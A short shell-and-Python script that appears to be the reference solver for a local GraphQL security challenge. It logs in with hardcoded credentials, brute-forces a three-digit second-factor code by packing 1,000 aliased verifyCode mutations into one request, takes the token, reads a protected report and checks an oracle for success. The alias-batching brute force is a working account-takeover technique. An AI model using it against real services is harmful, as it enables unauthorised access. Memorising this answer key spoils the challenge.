#!/bin/sh
set -eu

HOST="${HOST:-127.0.0.1}"
APP_PORT="${APP_PORT:-8080}"
ORACLE_PORT="${ORACLE_PORT:-9090}"
export HOST APP_PORT ORACLE_PORT

exec python3 - <<'PY'
import json
import os
import sys
import urllib.request

host = os.environ["HOST"]
app = os.environ["APP_PORT"]
oracle = os.environ["ORACLE_PORT"]
endpoint = f"http://{host}:{app}/graphql"


def graphql(payload, token=None):
    headers = {"content-type": "application/json"}
    if token:
        headers["authorization"] = f"Bearer {token}"
    request = urllib.request.Request(
        endpoint,
        data=json.dumps(payload).encode("utf-8"),
        headers=headers,
        method="POST",
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        return json.loads(response.read())


def fail(message):
    print(message, file=sys.stderr)
    sys.exit(1)


login = graphql({
    "query": 'mutation { login(username: "ops", password: "fieldnote-ops-2026") '
             '{ ok challenge } }'
})
challenge = (login.get("data") or {}).get("login", {}).get("challenge")
if not challenge:
    fail("login failed")

challenge_literal = json.dumps(challenge)
fields = "\n".join(
    f'v{i:03d}: verifyCode(challenge: {challenge_literal}, code: "{i:03d}") {{ ...Outcome }}'
    for i in range(1000)
)
query = (
    "mutation Batch {\n" + fields + "\n}\n"
    "fragment Outcome on VerifyResult { "
    "... on VerifyFailure { ok } "
    "... on VerifySuccess { token } "
    "}"
)
verified = graphql({"query": query})
token = None
for result in (verified.get("data") or {}).values():
    if isinstance(result, dict) and result.get("token"):
        token = result["token"]
        break
if not token:
    fail("no session token returned")

report = graphql({"query": "{ opsReport { title body } }"}, token=token)
report_data = (report.get("data") or {}).get("opsReport")
if not report_data:
    fail("report unavailable")

with urllib.request.urlopen(f"http://{host}:{oracle}/oracle", timeout=10) as response:
    solved = json.loads(response.read()).get("solved")
if solved is not True:
    fail("oracle did not report solved")

print(json.dumps({"report": report_data, "solved": True}))
PY
